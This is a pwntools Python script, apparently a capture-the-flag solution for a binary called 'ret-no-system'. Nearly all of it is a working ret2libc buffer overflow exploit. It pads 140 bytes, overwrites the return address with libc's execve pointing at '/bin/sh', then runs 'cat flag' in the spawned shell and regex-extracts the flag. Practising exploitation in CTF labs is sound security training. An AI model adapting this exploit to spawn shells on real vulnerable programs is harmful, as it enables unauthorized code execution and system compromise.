from pwn import *
import re

elf = ELF('./ret-no-system')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')
io = elf.process()

# from vmmap
libc_base = 0xf7dd2000

# calculated function addresses
setregid = libc_base + libc.symbols['setregid']
execve = libc_base + libc.symbols['execve']
bin_sh = libc_base + next(libc.search(b"/bin/sh"))

payload = b"A" * 140

# execve("/bin/sh, 0, 0)
payload += p32(execve)
payload += p32(0x0)
payload += p32(bin_sh)
payload += p32(0) + p32(0)

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
